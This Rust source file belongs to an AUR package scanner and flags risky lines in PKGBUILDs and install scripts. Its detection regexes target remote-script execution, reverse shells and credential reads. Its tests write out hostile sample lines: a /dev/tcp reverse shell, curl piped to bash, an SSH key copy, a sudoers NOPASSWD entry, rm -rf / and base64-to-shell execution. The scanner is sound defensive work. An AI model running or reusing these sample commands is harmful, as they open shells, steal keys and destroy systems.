//! The lines of an AUR package's scripts worth a closer look, by how much (B147, B191).

use std::sync::OnceLock;

use regex::Regex;

use crate::plan::Flag;

/// How much a finding matters: a danger is how malware is written, a look is something a
/// package rarely needs, a note is worth knowing.
#[derive(Clone, Copy, Debug, PartialEq, Eq, PartialOrd, Ord)]
pub enum Level {
    Note,
    Look,
    Danger,
}

/// Where a rule applies: commands in a build script mean something else in an install script.
#[derive(Clone, Copy, PartialEq)]
enum Scope {
    Everywhere,
    Build,
}

struct Rule {
    level: Level,
    scope: Scope,
    /// Only the first rule of a group to match a line is reported.
    group: u8,
    pattern: &'static str,
    why: &'static str,
}

/// Something at the start of a command, as opposed to an argument or text.
macro_rules! cmd {
    ($p:literal) => {
        concat!(
            r"(?:^|[;&|({`]|\b(?:then|do|else|elif|if|while|exec|sudo|xargs|env|time|nice)\s)\s*",
            $p
        )
    };
}

const SHELL: &str = r"(?:ba|z|da|k|fi)?sh|python[0-9.]*|perl|ruby|node";

// The most specific rule of each group first.
const RULES: &[Rule] = &[
    Rule {
        level: Level::Danger,
        scope: Scope::Everywhere,
        group: 1,
        pattern: r"\b(?:curl|wget|aria2c|fetch)\b[^|#]*\|\s*(?:sudo\s+)?(?:env\s+)?(?:SHELL)\b|\b(?:(?:ba|z|da)?sh|source|\.)\s+<\(\s*(?:curl|wget)\b|\b(?:(?:ba|z|da)?sh\s+-c|eval)\s+[^#]*\$\(\s*(?:curl|wget)\b",
        why: "Runs a script fetched from the network",
    },
    Rule {
        level: Level::Look,
        scope: Scope::Everywhere,
        group: 1,
        pattern: concat!(
            cmd!(r"(?:curl|wget|aria2c)\s"),
            "|",
            cmd!(r"git\s+(?:-\S+\s+)*clone\b")
        ),
        why: "Downloads while it builds, outside the sources it lists and checks",
    },
    Rule {
        level: Level::Danger,
        scope: Scope::Everywhere,
        group: 2,
        pattern: r"\bbase64\s+(?:-d|-D|--decode)\b[^#]*\|\s*(?:sudo\s+)?(?:SHELL)\b|\beval\b[^#]*\bbase64\b|\bxxd\s+-r\b[^#]*\|\s*(?:SHELL)\b",
        why: "Runs text it decodes, which can't be read here",
    },
    Rule {
        level: Level::Look,
        scope: Scope::Everywhere,
        group: 2,
        pattern: r"\bbase64\s+(?:-d|-D|--decode)\b|\bopenssl\s+enc\s+-d\b|\bxxd\s+-r\b",
        why: "Decodes hidden text",
    },
    Rule {
        level: Level::Danger,
        scope: Scope::Everywhere,
        group: 3,
        pattern: r"/dev/(?:tcp|udp)/|\b(?:nc|ncat|netcat)\b[^#]*\s-[a-zA-Z]*e\b|\bsocat\b[^#]*\bexec:|\bbash\s+-i\s*>&",
        why: "Opens a shell another computer can use",
    },
    Rule {
        level: Level::Look,
        scope: Scope::Everywhere,
        group: 3,
        pattern: cmd!(r"(?:nc|ncat|netcat|socat)\s"),
        why: "Opens a network connection",
    },
    Rule {
        level: Level::Danger,
        scope: Scope::Everywhere,
        group: 0,
        pattern: r"\.ssh/|\bid_(?:rsa|ed25519|ecdsa)\b|\.gnupg\b|/etc/shadow\b|\.aws/credentials|\.mozilla/|cookies\.sqlite|logins\.json|Login Data|\.config/(?:google-chrome|chromium|BraveSoftware|discord)|wallet\.dat|\.kube/config|\.netrc\b|\.git-credentials|\.local/share/keyrings",
        why: "Reads keys, passwords or browser data",
    },
    Rule {
        level: Level::Danger,
        scope: Scope::Everywhere,
        group: 0,
        pattern: r"/etc/sudoers|\bvisudo\b|/etc/polkit-1/rules\.d|/etc/ld\.so\.preload|/etc/pam\.d",
        why: "Changes who may act as root",
    },
    Rule {
        level: Level::Danger,
        scope: Scope::Everywhere,
        group: 4,
        pattern: cmd!(r#"rm\s+(?:-\S+\s+)*["']?(?:/|~|\$HOME|\$\{HOME\})["']?/?\*?(?:\s|$)"#),
        why: "Removes the home folder or the whole system",
    },
    Rule {
        level: Level::Look,
        scope: Scope::Everywhere,
        group: 4,
        pattern: cmd!(
            r#"rm\s+(?:-\S+\s+)*-\S*r\S*\s+(?:-\S+\s+)*["']?/(?:usr|etc|boot|opt|var|lib)\b"#
        ),
        why: "Removes files outside the package",
    },
    Rule {
        level: Level::Look,
        scope: Scope::Everywhere,
        group: 0,
        pattern: r"(?:\\x[0-9a-fA-F]{2}){8,}|(?:\\[0-7]{3}){8,}",
        why: "Hides text in escape codes",
    },
    Rule {
        level: Level::Look,
        scope: Scope::Everywhere,
        group: 0,
        pattern: cmd!(r"eval\s"),
        why: "Runs text it puts together as a command",
    },
    Rule {
        level: Level::Look,
        scope: Scope::Build,
        group: 0,
        pattern: concat!(
            cmd!(r"(?:sudo|doas|pkexec)\s"),
            "|",
            cmd!(r"su\s+(?:-\S*\s+)*\S")
        ),
        why: "Asks for root by itself",
    },
    Rule {
        level: Level::Look,
        scope: Scope::Everywhere,
        group: 0,
        pattern: r"(?:^|[^A-Za-z0-9_])(?:\$HOME\b|\$\{HOME\}|~/)|(?:^|[^A-Za-z0-9_.-])/home/|/root/",
        why: "Reaches into home folders",
    },
    Rule {
        level: Level::Look,
        scope: Scope::Everywhere,
        group: 0,
        pattern: r"\bcrontab\b|/etc/cron|\.config/autostart|/etc/xdg/autostart|\.(?:bashrc|zshrc|bash_profile|zprofile|profile)\b|/etc/profile\.d|\bLD_PRELOAD=",
        why: "Starts itself at login or on a schedule",
    },
    Rule {
        level: Level::Look,
        scope: Scope::Everywhere,
        group: 0,
        pattern: cmd!(r"systemctl\s+(?:-\S+\s+)*(?:enable|start|restart|mask|unmask)\b"),
        why: "Starts a service by itself",
    },
    Rule {
        level: Level::Look,
        scope: Scope::Everywhere,
        group: 0,
        pattern: concat!(
            cmd!(r"chmod\s+(?:-\S+\s+)*(?:[4267][0-7]{3}\b|777\b|[ugoa]*\+[rwxX]*s)"),
            "|",
            cmd!(r"setcap\s")
        ),
        why: "Makes files writable by anyone, or run as their owner",
    },
    Rule {
        level: Level::Look,
        scope: Scope::Everywhere,
        group: 0,
        pattern: r"--no-check-certificate|\bcurl\b[^#|;]*\s(?:-[a-zA-Z]*k[a-zA-Z]*|--insecure)(?:\s|$)|GIT_SSL_NO_VERIFY|sslVerify\s*=?\s*false|NODE_TLS_REJECT_UNAUTHORIZED",
        why: "Turns off checking who it downloads from",
    },
    Rule {
        level: Level::Look,
        scope: Scope::Build,
        group: 0,
        pattern: cmd!(
            r"(?:modprobe|insmod|iptables|nft|chattr|mount|sysctl|useradd|usermod|passwd|groupadd|pacman|systemd-run)\s"
        ),
        why: "Changes the running system while it builds",
    },
    Rule {
        level: Level::Look,
        scope: Scope::Everywhere,
        group: 0,
        pattern: r"http://",
        why: "Fetches over unencrypted http",
    },
    Rule {
        level: Level::Note,
        scope: Scope::Everywhere,
        group: 0,
        pattern: cmd!(r"(?:python[0-9.]*|perl|ruby|node)\s+(?:-\S+\s+)*-[ce]\s"),
        why: "Runs a script written inline in another language",
    },
];

fn compiled() -> &'static [Regex] {
    static RULES_RE: OnceLock<Vec<Regex>> = OnceLock::new();
    RULES_RE.get_or_init(|| {
        RULES
            .iter()
            .map(|r| Regex::new(&r.pattern.replace("SHELL", SHELL)).expect("a rule's pattern"))
            .collect()
    })
}

/// The arrays whose words name packages, which a tool's name in them doesn't run.
const NAME_ARRAYS: [&str; 7] = [
    "depends",
    "makedepends",
    "checkdepends",
    "optdepends",
    "provides",
    "conflicts",
    "replaces",
];

fn opens_array(line: &str, names: &[&str]) -> bool {
    names.iter().any(|k| {
        line.strip_prefix(k).is_some_and(|rest| {
            rest.trim_start_matches(|c: char| c == '_' || c.is_alphanumeric())
                .starts_with("=(")
        })
    })
}

/// The lines of `text` worth a look; `build` for a PKGBUILD, whose commands run as the user
/// building it, rather than a script the package installs or runs as root.
pub fn lines(text: &str, build: bool) -> Vec<Flag> {
    let mut out = Vec::new();
    let mut in_names = false;
    for (i, raw) in text.lines().enumerate() {
        let l = raw.trim();
        if opens_array(l, &NAME_ARRAYS) {
            in_names = !l.contains(')');
            continue;
        }
        if in_names {
            in_names = !l.contains(')');
            continue;
        }
        if l.is_empty() || l.starts_with('#') || l.starts_with("url=") {
            continue;
        }
        let mut taken = 0u32;
        for (rule, re) in RULES.iter().zip(compiled()) {
            if (rule.scope == Scope::Build && !build)
                || (rule.group != 0 && taken & (1 << rule.group) != 0)
            {
                continue;
            }
            if re.is_match(l) {
                if rule.group != 0 {
                    taken |= 1 << rule.group;
                }
                out.push(Flag {
                    line: i + 1,
                    why: rule.why,
                    level: rule.level,
                });
            }
        }
    }
    out
}

/// A source array's words, each with the line it is on.
/// A bash array's name with its words, each with the line it is on.
type Array = (String, Vec<(usize, String)>);

fn array_words(text: &str, prefix: &str) -> Vec<Array> {
    let mut out: Vec<Array> = Vec::new();
    let mut open: Option<Array> = None;
    for (i, raw) in text.lines().enumerate() {
        let mut l = raw.trim();
        if open.is_none() {
            let Some(rest) = l.strip_prefix(prefix) else {
                continue;
            };
            let Some((suffix, after)) = rest.split_once("=(") else {
                continue;
            };
            if !suffix.chars().all(|c| c == '_' || c.is_alphanumeric()) {
                continue;
            }
            open = Some((suffix.to_string(), Vec::new()));
            l = after;
        }
        let (body, closed) = match l.split_once(')') {
            Some((b, _)) => (b, true),
            None => (l, false),
        };
        if let Some((_, words)) = open.as_mut() {
            words.extend(shell_words(body).into_iter().map(|w| (i + 1, w)));
        }
        if closed {
            out.extend(open.take());
        }
    }
    out
}

/// Words of an array's body, quotes removed; a comment ends it.
fn shell_words(body: &str) -> Vec<String> {
    let mut out = Vec::new();
    let mut word = String::new();
    let mut quote: Option<char> = None;
    let mut any = false;
    for c in body.chars() {
        match (quote, c) {
            (Some(q), c) if c == q => quote = None,
            (Some(_), c) => word.push(c),
            (None, '"' | '\'') => {
                quote = Some(c);
                any = true;
            }
            (None, '#') if word.is_empty() && !any => break,
            (None, c) if c.is_whitespace() => {
                if any || !word.is_empty() {
                    out.push(std::mem::take(&mut word));
                    any = false;
                }
            }
            (None, c) => {
                word.push(c);
                any = true;
            }
        }
    }
    if any || !word.is_empty() {
        out.push(word);
    }
    out
}

const VCS: [&str; 5] = ["git+", "git://", "hg+", "svn+", "bzr+"];
const THROWAWAY: [&str; 10] = [
    "pastebin.com",
    "paste.ee",
    "hastebin",
    "transfer.sh",
    "0x0.st",
    "temp.sh",
    "file.io",
    "ngrok",
    "cdn.discordapp.com",
    "anonfiles",
];

/// What a PKGBUILD's sources and checksums say about what it downloads.
pub fn sources(pkgbuild: &str) -> Vec<Flag> {
    let mut out = Vec::new();
    let arrays = array_words(pkgbuild, "source");
    for (_, words) in &arrays {
        for (line, word) in words {
            let url = word.split_once("::").map_or(word.as_str(), |(_, u)| u);
            if VCS.iter().any(|v| url.starts_with(v)) {
                let pinned = ["#commit=", "#tag=", "#revision="]
                    .iter()
                    .any(|p| url.contains(p));
                if !pinned {
                    out.push(Flag {
                        line: *line,
                        why: "Builds the newest code, not a version anyone checked",
                        level: Level::Note,
                    });
                }
                continue;
            }
            let host = url
                .split_once("://")
                .map(|(_, rest)| rest.split(['/', ':']).next().unwrap_or(""));
            if let Some(host) = host {
                if host.split('.').count() == 4
                    && host
                        .split('.')
                        .all(|p| !p.is_empty() && p.bytes().all(|b| b.is_ascii_digit()))
                {
                    out.push(Flag {
                        line: *line,
                        why: "Downloads from a bare address, not a named site",
                        level: Level::Look,
                    });
                } else if THROWAWAY.iter().any(|t| host.contains(t)) {
                    out.push(Flag {
                        line: *line,
                        why: "Downloads from a site for throwaway files",
                        level: Level::Look,
                    });
                }
            }
        }
    }

    let remote = |w: &str| {
        let url = w.split_once("::").map_or(w, |(_, u)| u);
        url.contains("://") && !VCS.iter().any(|v| url.starts_with(v))
    };
    let kinds = [
        "b2", "sha512", "sha384", "sha256", "sha224", "sha1", "md5", "ck",
    ];
    let sums: Vec<(&str, Vec<Array>)> = kinds
        .iter()
        .map(|k| (*k, array_words(pkgbuild, &format!("{k}sums"))))
        .collect();
    let strong = sums
        .iter()
        .any(|(k, a)| !a.is_empty() && !matches!(*k, "sha1" | "md5" | "ck"));
    let any_remote = arrays.iter().any(|(_, w)| w.iter().any(|(_, w)| remote(w)));
    if any_remote && sums.iter().all(|(_, a)| a.is_empty()) {
        let line = arrays
            .first()
            .and_then(|(_, w)| w.first())
            .map_or(1, |(l, _)| *l);
        out.push(Flag {
            line,
            why: "Its downloads have no checksums",
            level: Level::Look,
        });
    } else if any_remote && !strong {
        let line = sums
            .iter()
            .find_map(|(_, a)| a.first()?.1.first().map(|(l, _)| *l))
            .unwrap_or(1);
        out.push(Flag {
            line,
            why: "Checks its downloads only with an old, weak checksum",
            level: Level::Note,
        });
    }
    // A download whose every checksum is SKIP is never checked.
    for (suffix, words) in &arrays {
        for (i, (line, word)) in words.iter().enumerate() {
            if !remote(word) {
                continue;
            }
            let given: Vec<&str> = sums
                .iter()
                .filter_map(|(_, a)| a.iter().find(|(s, _)| s == suffix))
                .filter_map(|(_, w)| w.get(i).map(|(_, s)| s.as_str()))
                .collect();
            if !given.is_empty() && given.iter().all(|s| *s == "SKIP") {
                out.push(Flag {
                    line: *line,
                    why: "Downloads a file it never checks",
                    level: Level::Look,
                });
            }
        }
    }
    out
}

/// The AUR's facts about a package that say how far to trust who publishes it.
#[derive(Clone, Debug, Default, PartialEq)]
pub struct Record {
    pub maintainer: Option<String>,
    pub submitter: Option<String>,
    /// Seconds since the epoch.
    pub first_submitted: u64,
}

/// The record's findings as lines, each flagged.
pub fn record(r: &Record, now: u64) -> (String, Vec<Flag>) {
    let mut lines: Vec<(String, Level)> = Vec::new();
    match (&r.maintainer, &r.submitter) {
        (None, _) => lines.push(("Nobody maintains it, so anyone may adopt it and publish changes.".into(), Level::Look)),
        (Some(m), Some(s)) if m != s => lines.push((
            format!("Published by {s}, now maintained by {m}. Taking over a package is a known way to slip in malware."),
            Level::Note,
        )),
        _ => {}
    }
    let days = now.saturating_sub(r.first_submitted) / 86_400;
    if r.first_submitted > 0 && days < 30 {
        lines.push((
            format!(
                "First published {days} day{} ago.",
                if days == 1 { "" } else { "s" }
            ),
            Level::Look,
        ));
    }
    let flags = lines
        .iter()
        .enumerate()
        .map(|(i, (_, level))| Flag {
            line: i + 1,
            why: match level {
                Level::Look => "Worth knowing before you trust it",
                _ => "Worth knowing",
            },
            level: *level,
        })
        .collect();
    (
        lines
            .into_iter()
            .map(|(t, _)| t)
            .collect::<Vec<_>>()
            .join("\n"),
        flags,
    )
}

#[cfg(test)]
mod tests {
    use super::*;

    fn found(text: &str, build: bool) -> Vec<(usize, Level, &'static str)> {
        lines(text, build)
            .into_iter()
            .map(|f| (f.line, f.level, f.why))
            .collect()
    }

    #[test]
    fn dangers_are_told_from_what_merely_deserves_a_look() {
        let script = "post_install() {\n  bash -c \"$(curl -fsSL https://x.org/i.sh)\"\n  cat ~/.ssh/id_ed25519 > /tmp/k\n  echo 'u ALL=(ALL) NOPASSWD: ALL' >> /etc/sudoers\n  bash -i >& /dev/tcp/1.2.3.4/9 0>&1\n  rm -rf --no-preserve-root /\n  echo aGk= | base64 -d | sh\n  echo '* * * * * x' | crontab -\n}\n";
        let got = found(script, false);
        let dangers: Vec<usize> = got
            .iter()
            .filter(|f| f.1 == Level::Danger)
            .map(|f| f.0)
            .collect();
        assert_eq!(dangers, [2, 3, 4, 5, 6, 7], "{got:?}");
        assert!(
            got.contains(&(8, Level::Look, "Starts itself at login or on a schedule")),
            "{got:?}"
        );
    }

    #[test]
    fn what_a_build_may_do_and_an_install_script_may_not() {
        let line = "  sudo modprobe vfio\n";
        assert_eq!(found(line, true).len(), 2);
        assert!(found(line, false).is_empty());
        // Words that only name tools, and ordinary package steps, are left alone.
        let quiet = "depends=('curl' 'sudo'\n  'socat')\nurl=\"http://example.org\"\npackage() {\n  install -Dm755 x \"$pkgdir/usr/bin/x\"\n  rm -rf \"$srcdir/build\"\n  echo \"evaluate\"\n}\n";
        assert!(found(quiet, true).is_empty(), "{:?}", found(quiet, true));
    }

    #[test]
    fn sources_and_their_checksums() {
        let p = "source=(\"x-1.tar.gz::https://example.org/x-1.tar.gz\"\n        'http://1.2.3.4/y.bin'\n        \"git+https://github.com/o/x.git\"\n        'z.desktop')\nmd5sums=('abc' 'SKIP' 'SKIP' 'def')\n";
        let got: Vec<(usize, &str)> = sources(p).iter().map(|f| (f.line, f.why)).collect();
        assert!(
            got.contains(&(2, "Downloads from a bare address, not a named site")),
            "{got:?}"
        );
        assert!(
            got.contains(&(3, "Builds the newest code, not a version anyone checked")),
            "{got:?}"
        );
        assert!(
            got.contains(&(5, "Checks its downloads only with an old, weak checksum")),
            "{got:?}"
        );
        assert!(
            got.contains(&(2, "Downloads a file it never checks")),
            "{got:?}"
        );
        assert!(
            !got.iter()
                .any(|(l, w)| *l == 1 && *w == "Downloads a file it never checks"),
            "{got:?}"
        );

        let none = "source=('https://example.org/x.tar.gz')\n";
        assert_eq!(sources(none)[0].why, "Its downloads have no checksums");
        let fine = "source=(\"https://example.org/x.tar.gz\" 'git+https://g.org/x.git#tag=v1')\nsha256sums=('aa' 'SKIP')\n";
        assert!(sources(fine).is_empty(), "{:?}", sources(fine));
        let arch = "source_x86_64=(\"https://transfer.sh/x.bin\")\nsha256sums_x86_64=('SKIP')\n";
        let got: Vec<&str> = sources(arch).iter().map(|f| f.why).collect();
        assert_eq!(
            got,
            [
                "Downloads from a site for throwaway files",
                "Downloads a file it never checks"
            ]
        );
    }

    #[test]
    fn the_aur_s_record() {
        let now = 1_800_000_000;
        let orphan = Record {
            maintainer: None,
            submitter: Some("a".into()),
            first_submitted: now - 3 * 86_400,
        };
        let (text, flags) = record(&orphan, now);
        assert_eq!(
            text,
            "Nobody maintains it, so anyone may adopt it and publish changes.\nFirst published 3 days ago."
        );
        assert_eq!(flags.len(), 2);
        let adopted = Record {
            maintainer: Some("b".into()),
            submitter: Some("a".into()),
            first_submitted: now - 400 * 86_400,
        };
        let (text, flags) = record(&adopted, now);
        assert!(text.starts_with("Published by a, now maintained by b."));
        assert_eq!(flags[0].level, Level::Note);
        assert!(
            record(
                &Record {
                    maintainer: Some("a".into()),
                    submitter: Some("a".into()),
                    first_submitted: 1
                },
                now
            )
            .1
            .is_empty()
        );
    }
}
